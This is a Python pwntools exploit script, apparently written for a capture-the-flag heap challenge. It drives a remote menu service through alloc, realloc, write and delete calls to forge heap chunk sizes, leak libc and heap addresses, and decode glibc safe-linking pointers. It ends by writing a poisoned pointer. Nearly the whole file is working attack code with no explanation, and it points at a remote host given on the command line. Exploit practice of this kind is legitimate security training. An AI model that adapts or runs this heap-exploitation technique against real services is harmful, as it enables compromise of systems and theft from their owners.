#!/usr/bin/env python3

from pwn import *

context.clear(arch='amd64', os='linux')

BIN  = './chall'
LIBC = './libc.so.6'

POP3 = 0x000000000012602d # : pop rbx ; pop r14 ; pop rbp ; ret
RET  = 0x000000000002882f # : ret

def start():
  global io
  io = remote('localhost', 31337) if args.LOCAL else remote(sys.argv[1], int(sys.argv[2]))

def stop():
  global io
  io.close()

def rnd(N):
  return b''.join(random.choice(string.ascii_letters + string.digits).encode() for _ in range(N))

def decrypt_safelink(ptr):
  key   = 0
  plain = 0
  for i in range(1, 6):
    bits = 64-12*i
    if bits < 0:
      bits = 0
    plain = ((ptr ^ key) >> bits) << bits
    key   = plain >> 12
  return plain

ST_OK           = 0
ST_BAD_CMD      = 1
ST_BAD_SIZE     = 2
ST_SLOT_USED    = 3
ST_SLOT_EMPTY   = 4
ST_ALLOC_FAILED = 5
ST_IO           = 6

def status_name(st):
    names = {
        ST_OK: "ST_OK",
        ST_BAD_CMD: "ST_BAD_CMD",
        ST_BAD_SIZE: "ST_BAD_SIZE",
        ST_SLOT_USED: "ST_SLOT_USED",
        ST_SLOT_EMPTY: "ST_SLOT_EMPTY",
        ST_ALLOC_FAILED: "ST_ALLOC_FAILED",
        ST_IO: "ST_IO",
    }
    return names.get(st, f"UNKNOWN_STATUS_{st:#x}")

def recv_status(io):
    st = u8(io.recvn(1))
    if st != ST_OK:
        raise RuntimeError(status_name(st))
    return st

def alloc(size):
    io.send(bytes([1]) + p32(size))
    recv_status(io)

def realloc(size):
    io.send(bytes([2]) + p32(size))
    recv_status(io)

def read(size):
    io.send(bytes([3]))
    recv_status(io)
    return io.recvn(size)

def write(data):
    io.send(bytes([4]) + data)
    recv_status(io)

def delete():
    io.send(bytes([5]))
    recv_status(io)

def xpl01t():

  start()
  libc = ELF(LIBC)

  alloc(0x18)
  delete()
  alloc(0x10)
  delete()
  alloc(0x600)
  p  = b''
  p += b'X'*0x420
  p += p64(0x21)
  p += b'X'*0x18
  p += p64(0x21)
  p  = p.ljust(0x600, b'X')
  write(p)
  delete()
  alloc(0x30)
  delete()
  alloc(0x18)
  write(b'X'*0x10+p64(0x431))
  realloc(0x10)
  delete()
  alloc(0x30)
  delete()
  alloc(0x420)
  libc_leak = u64(read(0x420)[:0x08])
  log.info(f'libc leak @ {libc_leak:#x}')
  libc.address = libc_leak - 0x203b20
  log.info(f'libc      @ {libc.address:#x}')
  pause()
  delete()
  alloc(0x40)
  delete()
  alloc(0x50)
  delete()
  alloc(0x18)
  write(b'X'*0x10+p64(0x81))
  realloc(0x10)
  delete()
  alloc(0x40)
  delete()
  alloc(0x70)
  heap = u64(read(0x70)[0x48:0x50]) << 12
  log.info(f'heap      @ {heap:#x}')
  pause()
  delete()
  alloc(0x40)
  delete()
  alloc(0x30)
  delete()
  alloc(0x60)
  delete()
  pause()
  alloc(0x40)
  write(b'X'*0x30+p64(0x21)+p64(heap >> 12))
  realloc(0x30)
  io.recvall()

if __name__ == '__main__':
  xpl01t()
